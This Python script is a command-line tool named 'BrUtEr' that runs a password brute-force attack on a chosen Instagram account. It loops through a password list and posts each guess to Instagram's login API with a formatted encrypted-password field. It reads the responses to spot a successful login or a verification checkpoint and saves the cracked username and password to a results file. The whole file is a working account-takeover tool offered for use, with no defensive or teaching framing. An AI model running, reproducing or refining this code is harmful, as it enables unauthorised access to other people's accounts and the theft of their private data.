#!/usr/bin/env python3

import argparse
import sys
import time
import os
import json
from datetime import datetime


sys.path.append(os.path.dirname(os.path.abspath(__file__)))

from utils.browser import BrowserSession
from utils.password_loader import PasswordLoader
from utils.logger import Logger

class InstagramBruteForcer:
    def __init__(self, username, password_file, delay=2, verbose=False):
        self.username = username
        self.password_file = password_file
        self.delay = delay
        self.verbose = verbose
        self.logger = Logger()
        self.browser = BrowserSession()
        self.password_loader = PasswordLoader(password_file)
        self.attempts = 0
        self.successful = False
        

        os.makedirs('results', exist_ok=True)
    
    def encrypt_password(self, password):

        import time
        timestamp = int(time.time())
        return f"#PWD_INSTAGRAM_BROWSER:0:{timestamp}:{password}"
    
    def attempt_login(self, password):

        try:
            session_data = self.browser.get_session_data()
            

            data = {
                'username': self.username,
                'enc_password': self.encrypt_password(password),
                'queryParams': '{}',
                'optIntoOneTap': 'false',
                'trustedDeviceRecords': '{}',
            }
            

            response = session_data['session'].post(
                'https://www.instagram.com/api/v1/web/accounts/login/ajax/',
                data=data,
                headers=session_data['headers'],
                cookies=session_data['cookies'],
                timeout=10
            )
            
            return self._analyze_response(response, password)
            
        except Exception as e:
            self.logger.error(f"Request failed: {e}")
            return False
    
    def _analyze_response(self, response, password):

        self.attempts += 1
        
        try:
            if response.status_code == 200:
                response_data = response.json()
                
                if response_data.get('authenticated'):
                    self.logger.found(f"SUCCESS! Password found: {password}")
                    self._save_result(self.username, password, True)
                    return True
                
                elif response_data.get('user'):
                    if self.verbose:
                        self.logger.info(f"Failed: {password} - Wrong password")
                    return False
                
                elif 'checkpoint_required' in response.text:
                    self.logger.warning("Checkpoint required - verification needed")
                    self._save_result(self.username, password, "CHECKPOINT")
                    return "CHECKPOINT"
                
                else:
                    if self.verbose:
                        self.logger.info(f"Failed: {password} - Unknown response: {response.text[:100]}")
                    return False
            else:
                if self.verbose:
                    self.logger.info(f"Failed: {password} - Status code: {response.status_code}")
                return False
                
        except Exception as e:
            self.logger.error(f"Error analyzing response: {e}")
            return False
    
    def _save_result(self, username, password, status):

        result_file = os.path.join('results', f"results_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
        
        with open(result_file, 'a', encoding='utf-8') as f:
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            if status is True:
                f.write(f"[{timestamp}] SUCCESS - {username}:{password}\n")
            elif status == "CHECKPOINT":
                f.write(f"[{timestamp}] CHECKPOINT - {username}:{password} (Verification required)\n")
            else:
                f.write(f"[{timestamp}] FAILED - {username}:{password}\n")
    
    def run(self):

        self.logger.info("Starting Instagram Brute Force Attack")
        self.logger.info(f"Target: {self.username}")
        self.logger.info(f"Password file: {self.password_file}")
        

        is_valid, message = self.password_loader.validate_file()
        if not is_valid:
            self.logger.error(message)
            return False
        

        try:
            passwords = self.password_loader.load_passwords()
            total_passwords = self.password_loader.get_password_count()
            self.logger.info(f"Loaded {total_passwords} passwords")
            
        except Exception as e:
            self.logger.error(f"Failed to load passwords: {e}")
            return False
        

        self.logger.info("Initializing browser session...")
        if not self.browser.get_csrf_token():
            self.logger.warning("Could not get CSRF token, continuing anyway...")
        

        self.logger.info("Starting attack...")
        start_time = time.time()
        
        for i, password in enumerate(passwords, 1):
            if self.successful:
                break
                
            if not self.verbose:
                print(f"\rAttempt {i}/{total_passwords}: Testing...", end='', flush=True)
            else:
                self.logger.info(f"Attempt {i}/{total_passwords}: Trying '{password}'")
            
            result = self.attempt_login(password)
            
            if result is True:
                self.successful = True
                break
            elif result == "CHECKPOINT":
                self.logger.found("Checkpoint reached - password might be correct!")
                break
            

            if i < total_passwords and not self.successful:
                time.sleep(self.delay)
        

        elapsed_time = time.time() - start_time
        print("\n" + "="*50)
        self.logger.info(f"Attack completed in {elapsed_time:.2f} seconds")
        self.logger.info(f"Total attempts: {self.attempts}")
        
        if not self.successful:
            self.logger.warning("No valid password found")
        
        return self.successful

def main():
    parser = argparse.ArgumentParser(description='Instagram Brute Force Tool - BrUtEr')
    
    parser.add_argument('-u', '--username', required=True, help='Target Instagram username')
    parser.add_argument('-p', '--passwords', required=True, help='Path to password file')
    parser.add_argument('-d', '--delay', type=float, default=2, help='Delay between attempts (seconds)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    
    args = parser.parse_args()
    

    print(r'''
 .S_SSSs     .S_sSSs     .S       S.   sdSS_SSSSSSbs    sSSs   .S_sSSs    
.SS~SSSSS   .SS~YS%%b   .SS       SS.  YSSS~S%SSSSSP   d%%SP  .SS~YS%%b   
S%S   SSSS  S%S   `S%b  S%S       S%S       S%S       d%S'    S%S   `S%b  
S%S    S%S  S%S    S%S  S%S       S%S       S%S       S%S     S%S    S%S  
S%S SSSS%P  S%S    d*S  S&S       S&S       S&S       S&S     S%S    d*S  
S&S  SSSY   S&S   .S*S  S&S       S&S       S&S       S&S_Ss  S&S   .S*S  
S&S    S&S  S&S_sdSSS   S&S       S&S       S&S       S&S~SP  S&S_sdSSS   
S&S    S&S  S&S~YSY%b   S&S       S&S       S&S       S&S     S&S~YSY%b   
S*S    S&S  S*S   `S%b  S*b       d*S       S*S       S*b     S*S   `S%b  
S*S    S*S  S*S    S%S  S*S.     .S*S       S*S       S*S.    S*S    S%S  
S*S SSSSP   S*S    S&S   SSSbs_sdSSS        S*S        SSSbs  S*S    S&S  
S*S  SSY    S*S    SSS    YSSP~YSSY         S*S         YSSP  S*S    SSS  
SP          SP                              SP                SP          
Y           Y                               Y                 Y           
    ''')
    
    try:
        bruteforcer = InstagramBruteForcer(
            username=args.username,
            password_file=args.passwords,
            delay=args.delay,
            verbose=args.verbose
        )
        
        bruteforcer.run()
        
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"\n[!] Error: {e}")
        sys.exit(1)

if __name__ == '__main__':
    main()